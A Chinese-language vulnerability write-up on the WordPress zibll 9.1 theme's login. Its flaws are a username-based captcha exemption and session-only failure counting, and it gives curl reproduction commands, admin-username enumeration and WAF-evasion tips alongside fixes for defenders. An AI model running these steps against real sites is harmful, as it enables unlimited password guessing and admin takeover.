# WordPress + 子比主题 zibll 9.1：管理员用户名豁免人机校验 + 失败频率仅记 $_SESSION

> 与 kb#28613（`zibll-9-1-user-signin-captcha-bypass-nonce-session`）是**同一入口的两个不同缺陷层**：
> 那条是「带 nonce+同会话即可省略滑块字段」；本条是「站点白名单直接按用户名豁免滑块，连 nonce 都不需要」+「失败频率限制纯会话级」。
> 打同一目标时两条可并列验证，判据都以 62B / 98B 二分作为锚点。

## 0. 指纹与前提
- `GET /feed/` → `<generator>https://wordpress.org/?v=<ver></generator>`；主题 `style.css` → `Version: 9.1`。
- `/wp-login.php` 全量 302 到 `/user-sign/?tab=signin`；登录页含
  `<input machine-verification="slider" ... name="captcha_mode" value="slider">`。
- 零账号、零 Cookie。管理员登录名可用 `/wp-json/wp/v2/users?per_page=100` 匿名枚举。
- 全部请求 `curl -sk --noproxy '*'` 直连；串行 ≥1.2s；只做小样本点值，不做字典喷洒。

## 1. 缺陷 A：按用户名豁免人机校验（源码级归因）
zibll 9.1 `action/sign_register.php:206`：

```php
if (_pz('verification_signin_exclude') !== $_POST['username']) {
    zib_ajax_man_machine_verification('img_yz_signin');
}
```

即：只要 `$_POST['username']` 等于后台配置项 `verification_signin_exclude` 的值，整个 `zib_ajax_man_machine_verification()`
分支被跳过。实践上该配置常被填成管理员登录名（站点把"给自己免验证"当便利），于是：

- 该用户名**永久**不过滑块；
- 该豁免在请求形态上表现为**不需要 Cookie、不需要 `_wpnonce`、不需要任何 captcha 字段**。

### 复现（三态对照，缺一不可）
```bash
H='https://<HOST>'; UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 白名单用户名（零 Cookie / 零 nonce / 零 captcha）
curl -sk --noproxy '*' -A "$UA" -X POST "$H/wp-admin/admin-ajax.php" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $H/user-sign/?tab=signin" \
  --data-urlencode 'action=user_signin' --data-urlencode 'username=<admin_slug>' \
  --data-urlencode 'password=<明显错误的口令>' --data-urlencode 'remember=forever' \
  -w '\n[%{http_code} %{size_download}B]\n'
# → 200 / 62B  {"error":1,"msg":"账号或密码错误"}

# ② 非白名单用户名（同形态，只改 username）
# → 200 / 98B  {"error":1,"msg":"环境异常，请刷新后重新提交"}
```

判定：两者仅 `username` 不同，响应在字节长度与文案上明确二分 ⇒ 差异来自**用户名白名单**，
而不是全局未校验，也不是会话/nonce 问题。

## 2. 缺陷 B：失败频率限制纯 `$_SESSION` 记账
zibll 9.1 `action/function.php:141-172`，全部状态落在
`$_SESSION['zib_check_count_signin']` / `$_SESSION['zib_check_time_signin']`，
**无 IP 维度、无账号维度**。

```bash
# ③ 固定同一 PHPSESSID（先 GET /user-sign/?tab=signin 取 jar），1.5s/发 连打 8 发
#    #1~#5 → 200/62B 「账号或密码错误」
#    #6    → 200/94B 「错误次数过多，请26秒后再试」
#    #7    → 200/94B 「错误次数过多，请23秒后再试」

# ④ 每发丢弃 Cookie、全新会话（不预取页面），1.2s/发 连续重放
#    → 全部 200/62B，零 94B/95B、零 429、零 403
```

判定：同一会话第 6 发起出现 94B「错误次数过多」；换会话后第 6 发不再出现 ⇒ 计数键是会话，不是 IP/账号 ⇒ 在线口令验证次数无上限。

## 3. 并行通道判否（避免误判「还有第二条路」）
```bash
curl -sk --noproxy '*' -X POST "$H/xmlrpc.php" -H 'Content-Type: text/xml' \
  --data '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>'
# → 200 / 348B，仅 system.multicall / system.listMethods / system.getCapabilities
# → wp.getUsersBlogs 返回 -32601 "requested method wp.getUsersBlogs does not exist"
```
⇒ xmlrpc 已被裁剪为元方法，不能作为并行在线口令通道（省掉一轮无用功）。

## 4. 判据表
| 现象 | 含义 |
|---|---|
| 零 Cookie 请求白名单用户名 → 200 / 62B `账号或密码错误` | 人机校验被按用户名豁免（本缺陷成立） |
| 同形态换用户名 → 200 / 98B `环境异常，请刷新后重新提交` | 阴性对照，证明豁免是用户名维度的 |
| 同会话第 6 发起 200 / 94B `错误次数过多，请NN秒后再试` | 频率限制存在且按会话 |
| 换会话后不再出现 94B | 频率限制可无限绕过（本缺陷成立） |
| 全站任意用户名都回 62B | 不是本条（可能是全局未启用滑块），另判 |
| 401/403/挑战页 | 前置 WAF/CF 拦截，换出口或直连源站 |

> 62B / 98B / 94B 均与主题版本相关，换目标必须先分别取三种基线，不要只看 HTTP 码。

## 5. 影响
管理员账号的登录路径上，两层自动化防护同时失效：
1) 人机校验（白名单豁免 → 永不执行）；
2) 失败频率限制（会话级 → 每发换会话即归零）。
验证者可用任意速率在线验证该账号口令；一旦命中即得 WordPress 后台（插件/主题编辑、用户管理、可进一步写 webshell）。
若口令同时被复用，可直接外延到同运营方的其它系统。

## 6. 边界
- 未取得任何会话/后台权限（有界口令验证未命中时，交付的是「防护层完整失效」而非后台权限）。
- 不做字典喷洒/并发压测；口令类只做有界点值抽样。
- 仅打站点自身管理员名，未尝试第三方账号。

## 7. 修复要点（供防守方）
1) 删除/禁用 `verification_signin_exclude` 这类按用户名豁免的开关，或至少禁止填管理员账号；
2) 人机校验必须在服务端强制且绑定一次性票据，不接受字段缺省形态；
3) 失败计数改为 **账号 + 来源 IP + 全局** 三维，落库而非 `$_SESSION`；加递增延迟与临时封禁；
4) 关闭 `/wp-json/wp/v2/users` 匿名列表，避免管理员登录名可枚举；
5) 后台启用 2FA。